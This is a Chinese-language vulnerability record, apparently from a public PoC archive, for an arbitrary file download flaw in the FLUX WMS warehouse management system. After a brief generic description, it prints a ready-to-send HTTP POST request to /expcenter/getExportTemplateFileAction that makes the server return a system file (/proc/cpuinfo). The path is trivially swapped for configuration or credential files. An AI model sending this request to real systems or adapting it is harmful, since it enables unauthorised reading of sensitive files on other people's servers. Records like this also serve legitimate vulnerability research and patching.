---
title: FLUX-WMS-富勒仓储管理系统 getExportTemplateFileAction 任意文件下载漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: FLUX WMS富勒 仓储 管理系统
published: '2025-06-26 15:46:46'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/515dfffa-7a1c-4cd5-b847-c0f5a7949a3f
biupoc_url: https://poc.biu.life/ti/jD5RHnMNRk4d_0JoSHo8srrg_rcIUf0qO6F7ufKHuYOCNU5G9lP8x_BFTuTRY5YbnL2FEpuqZ8uHf0DOD6CLzYUuiN71rSMMQJcC6sC-8iS6kwgV_FRYgvu0PoaR1w9BLsGNQyd_BF48wJJbVorEXnI
references:
- https://www.ddpoc.com/DVB-2025-9958.html
- https://cn-sec.com/archives/4441494.html
- https://cn-sec.com/archives/4422934.html
- https://blog.csdn.net/shly2009/article/details/118894003
---

# FLUX-WMS-富勒仓储管理系统 getExportTemplateFileAction 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jD5RHnMNRk4d_0JoSHo8srrg_rcIUf0qO6F7ufKHuYOCNU5G9lP8x_BFTuTRY5YbnL2FEpuqZ8uHf0DOD6CLzYUuiN71rSMMQJcC6sC-8iS6kwgV_FRYgvu0PoaR1w9BLsGNQyd_BF48wJJbVorEXnI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：FLUX WMS富勒 仓储 管理系统
- **收录日期**：2025-06-26 15:46:46
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /expcenter/getExportTemplateFileAction HTTP/1.1
Host:
Content-Type: application/x-www-form-urlencoded

dowmLoadUrl=/proc/cpuinfo&fileName=web
```

独立文件：[`pocs/2025/2025_flux-wms-富勒仓储管理系统-getexporttemplatefileaction-任意文件下载漏洞.http`](../../pocs/2025/2025_flux-wms-富勒仓储管理系统-getexporttemplatefileaction-任意文件下载漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/515dfffa-7a1c-4cd5-b847-c0f5a7949a3f
- https://www.ddpoc.com/DVB-2025-9958.html
- https://cn-sec.com/archives/4441494.html
- https://cn-sec.com/archives/4422934.html
- https://blog.csdn.net/shly2009/article/details/118894003
